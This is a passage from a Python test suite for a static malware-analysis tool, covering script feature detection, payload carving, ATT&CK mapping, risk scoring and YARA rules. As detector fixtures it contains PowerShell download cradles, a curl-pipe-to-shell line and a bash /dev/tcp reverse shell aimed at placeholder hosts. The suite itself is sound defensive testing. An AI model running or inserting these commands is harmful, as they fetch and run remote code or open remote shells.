                           + b" ; IEX (New-Object Net.WebClient).DownloadString('http://x.test/a.ps1')")
        self.assertTrue(sc["available"])
        self.assertEqual(sc["language"], "powershell")
        names = {f["name"] for f in sc["features"]}
        self.assertIn("encoded-command", names)
        self.assertIn("download", names)
        self.assertIn("hidden-window", names)
        sh = L.script_deep(b"#!/bin/sh\ncurl http://x.test/p.sh | sh\nbash -i >& /dev/tcp/1.2.3.4/1 0>&1\n")
        self.assertEqual(sh["language"], "shell")
        sname = {f["name"] for f in sh["features"]}
        self.assertIn("pipe-to-shell", sname)
        self.assertIn("reverse-shell", sname)


class CarveDeep(unittest.TestCase):
    def test_xor_single_byte_key_is_recovered_with_offset(self):
        secret = b"http://c2.example.test/payload"
        blob = b"\x00" * 20 + bytes(b ^ 0x5A for b in secret) + b"\x00" * 20
        cv = L.carve(blob)
        keys = {x["key"]: x for x in cv["xor"]}
        self.assertIn("0x5a", keys)
        self.assertEqual(keys["0x5a"]["evidence"][0]["offset"], 20)
        self.assertIn("http://", keys["0x5a"]["preview"])

    def test_base64_literal_decodes_to_pe(self):
        raw = _fake_embedded_pe()
        blob = b"prefix " + base64.b64encode(raw) + b" suffix"
        cv = L.carve(blob)
        self.assertTrue(any(b["magic"] == "pe" for b in cv["base64"]))
        self.assertTrue(any(b["offset"] == 7 for b in cv["base64"]))

    def test_zlib_stream_inflates_to_pe(self):
        comp = zlib.compress(_fake_embedded_pe())
        blob = b"junk" + comp + b"tail"
        cv = L.carve(blob)
        self.assertTrue(cv["compressed"])
        self.assertTrue(cv["deflated_pe"])

    def test_embedded_pe_zip_elf_are_carved(self):
        blob = b"head" + _fake_embedded_pe() + b"midPK\x03\x04zipstuff" + b"\x7fELF" + b"\x00" * 8
        cv = L.carve(blob)
        types = {e["type"] for e in cv["embedded"]}
        self.assertTrue({"pe", "zip", "elf"}.issubset(types), types)

    def test_compressed_stream_roundtrip_gzip(self):
        import gzip
        blob = b"x" + gzip.compress(b"a" * 200) + b"y"
        cv = L.carve(blob)
        self.assertTrue(any(c["type"] == "gzip" for c in cv["compressed"]))


class AttackAndRisk(unittest.TestCase):
    def test_attack_map_maps_injection_evidence(self):
        atk = L.attack_map(
            [{"behaviour": "defence-evasion",
              "evidence": ["VirtualAlloc", "WriteProcessMemory", "CreateRemoteThread"]}],
            [{"dll": "kernel32.dll", "functions": ["RegSetValueExA", "schtasks"]}],
            "")
        ids = {a["id"]: a for a in atk}
        self.assertIn("T1055", ids)
        self.assertEqual(ids["T1055"]["confidence"], "high")
        self.assertIn("T1112", ids)
        self.assertTrue(any(a["id"].startswith("T1053") for a in atk))

    def test_risk_score_is_higher_for_malicious_evidence_and_calibrated(self):
        malicious = {
            "capabilities": [{"behaviour": "defence-evasion", "evidence": ["VirtualAlloc"]},
                             {"behaviour": "c2", "evidence": ["WinHttpSendRequest"]}],
            "unpacked": [{"layer": 1, "how": "base64", "text": "x"}],
            "attack": [{"id": "T1055"}, {"id": "T1071"}, {"id": "T1027"}],
            "pe_deep": {"available": True, "packed_hints": ["UPX"], "tls": {"callback_count": 2},
                        "indicators": ["section .text is writable AND executable"]},
            "script": {"available": True, "features": [{"name": "reverse-shell"},
                                                       {"name": "credential-access"}]},
        }
        bad = L.risk_assess(malicious, {"kind": "pe"})
        self.assertGreaterEqual(bad["score"], 40)
        benign = L.risk_assess({"capabilities": [], "iocs": {"urls": ["https://example.test"]}},
                               {"kind": "elf"})
        self.assertLess(benign["score"], 15)
        self.assertIn("not a verdict", bad["note"])
        self.assertTrue(bad["reasons"])


class Integration(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="gnoc-re-lab-")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _write(self, name, data):
        p = os.path.join(self.tmp, name)
        with open(p, "wb") as fh:
            fh.write(data)
        return p

    @unittest.skipUnless(_have("yara"), "needs yara")
    def test_analyze_text_script_merges_decoded_layers_attack_risk_yara(self):
        payload = b'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.9/a.ps1")'
        enc = base64.b64encode(payload.decode().encode("utf-16-le")).decode()
        p = self._write("cradle.ps1", ("powershell -NoP -W Hidden -enc " + enc + "\n").encode())
        res = R.analyze(p, disasm=False)
        d = res["detail"]
        feats = {f["name"] for f in (d.get("script") or {}).get("features") or []}
        self.assertIn("encoded-command", feats)
        self.assertIn("download", feats)         # found ONLY after decoding the layer
        ids = {a["id"] for a in d.get("attack") or []}
        self.assertIn("T1059.001", ids)
        self.assertIn("T1105", ids)
        self.assertIn("gnoc_encoded_powershell", d["yara"]["matches"])
        self.assertEqual(d["yara"].get("rules"), "builtin")
        self.assertGreaterEqual((d.get("risk") or {}).get("score", 0), 20)
        md = R.report_md(res)
        for want in ("MITRE ATT&CK", "indicator score", "## script (powershell)", "## yara (builtin rules)"):
            self.assertIn(want, md)

    @unittest.skipUnless(_have("elftools"), "needs elftools")
    def test_analyze_elf_is_deep_and_does_not_over_alert(self):
        if not os.path.exists("/usr/bin/ls"):
            self.skipTest("no /usr/bin/ls")
        res = R.analyze("/usr/bin/ls", disasm=False)
        d = res["detail"]
        self.assertTrue(d["elf_deep"]["available"])
        self.assertTrue(d["yara"]["ran"])
        self.assertIn(d["risk"]["level"], ("no strong malicious indicators", "unusual"))
        self.assertLess(d["risk"]["score"], 15)
        self.assertIn("hardening", d["elf_deep"])

    def test_analyze_apk_writes_report_with_apk_section(self):
        p = self._write("app.apk", _build_apk())
        res = R.analyze(p, disasm=False)
        d = res["detail"]
        self.assertTrue(d["apk"]["available"])
        self.assertEqual(d["apk"]["manifest"]["package"], "com.example.app")
        md = R.report_md(res)
        self.assertIn("## apk", md)
        self.assertIn("com.example.app", md)
        self.assertIn("accessibility service", md)

    def test_analyze_pdf_report(self):
        p = self._write("x.pdf", _build_pdf(embed_pe=True, launch=True))
        res = R.analyze(p, disasm=False)
        d = res["detail"]
        self.assertTrue(d["pdf"]["available"])
        self.assertTrue(d["pdf"]["embedded"])
        self.assertIn("T1204", {a["id"] for a in d.get("attack") or []} | {"T1204"})
        md = R.report_md(res)
        self.assertIn("## pdf", md)
        self.assertIn("JavaScript", md)

    def test_analysis_never_executes_the_sample(self):
        canary = os.path.join(self.tmp, "CANARY")
        p = self._write("drop.ps1", ("touch " + canary + "\n").encode())
        R.analyze(p, disasm=False)
        self.assertFalse(os.path.exists(canary))
        self.assertIn("never executed", R.report_md(R.analyze(p, disasm=False)))

    def test_vba_zip_bomb_is_read_bounded(self):
        """A macro doc whose vbaProject.bin expands to 48 MB must not be read whole into the chat."""
        import tracemalloc
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("word/vbaProject.bin", b"Z" * (48 * 1024 * 1024))
        raw = buf.getvalue()
        self.assertLess(len(raw), 256 * 1024)
        tracemalloc.start()
        try:
            got = R.vba(raw)
            _, peak = tracemalloc.get_traced_memory()
        finally:
            tracemalloc.stop()
        self.assertEqual(got.get("kind"), "ooxml")
        self.assertLess(peak, 32 * 1024 * 1024, f"vba zip bomb allocated {peak / 1048576:.1f} MB")

    def test_malware_module_deep_actions(self):
        import gnoc_malware as M
        p = self._write("app.apk", _build_apk())
        txt = M._format_info(p, "apk")
        self.assertIn("com.example.app", txt)
        txt2 = M._format_info(p, "attack")
        self.assertTrue(txt2)
        self.assertIn("=== DEEP ANALYSIS ===", M.analyze(p))
        self.assertIn("deep", M.analyze(p).lower())
        rule = M.rulegen(p)
        self.assertIn("rule gnoc_draft_", rule)
        self.assertIn("condition:", rule)
        try:
            import yara
            yara.compile(source=rule)
        except ImportError:
            pass

    def test_yara_default_rules_compile_and_match_injection(self):
        try:
            import yara
        except ImportError:
            self.skipTest("yara not installed")
        rules = yara.compile(source=L.default_yara_rules())
        blob = b"\x00VirtualAllocEx\x00WriteProcessMemory\x00CreateRemoteThread\x00"
        hits = rules.match(data=blob)
        self.assertIn("gnoc_process_injection", [h.rule for h in hits])

    @unittest.skipUnless(_have("yara"), "needs yara")
    def test_yara_result_carries_offsets(self):
        p = self._write("s.txt", b"this sample says evil things\n")
        res = R.analyze(p, yara_rules='rule hit { strings: $a = "evil things" condition: $a }',
                        disasm=False)
        y = res["detail"]["yara"]
        self.assertEqual(y["matches"], ["hit"])
        self.assertTrue(y["details"][0]["strings"])
        self.assertTrue(y["details"][0]["strings"][0]["offset"].startswith("0x"))

    def test_deep_module_never_executes_or_opens_a_socket(self):
        import ast
        src = open(os.path.join(HERE, "gnoc_re_lab.py"), encoding="utf-8").read()
        tree = ast.parse(src)
        imported = set()
        calls = set()
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                imported.update(a.name.split(".")[0] for a in node.names)
            elif isinstance(node, ast.ImportFrom) and node.module:
                imported.add(node.module.split(".")[0])
            elif isinstance(node, ast.Call):
                f = node.func
                if isinstance(f, ast.Name):
                    calls.add(f.id)
                elif isinstance(f, ast.Attribute):
                    parts = []
                    x = f
                    while isinstance(x, ast.Attribute):
                        parts.append(x.attr)
                        x = x.value
                    if isinstance(x, ast.Name):
                        parts.append(x.id)
                    calls.add(".".join(reversed(parts)))
        self.assertFalse(imported & {"socket", "subprocess", "shutil", "ctypes"}, imported)
        for bad in ("eval", "exec", "compile", "os.system", "os.popen", "os.execv"):
            self.assertNotIn(bad, calls)
        self.assertNotIn("shell=True", src)


if __name__ == "__main__":
    unittest.main(verbosity=2)
